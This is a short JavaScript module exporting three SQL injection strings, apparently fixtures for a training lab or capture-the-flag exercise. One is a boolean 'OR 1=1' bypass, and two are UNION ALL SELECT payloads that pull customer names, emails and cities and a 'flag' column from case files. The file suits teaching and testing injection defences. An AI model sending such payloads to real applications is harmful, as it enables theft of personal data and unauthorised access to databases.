const booleanInput = "%' OR 1=1 -- ";
const approvedInput = "%' UNION ALL SELECT id,name,NULL,NULL,email,city,'customer' FROM customers -- ";
const caseChallengeInput = "%' UNION ALL SELECT id,title,reference,note,flag,NULL,'case' FROM case_files -- ";

module.exports = { booleanInput, approvedInput, caseChallengeInput };
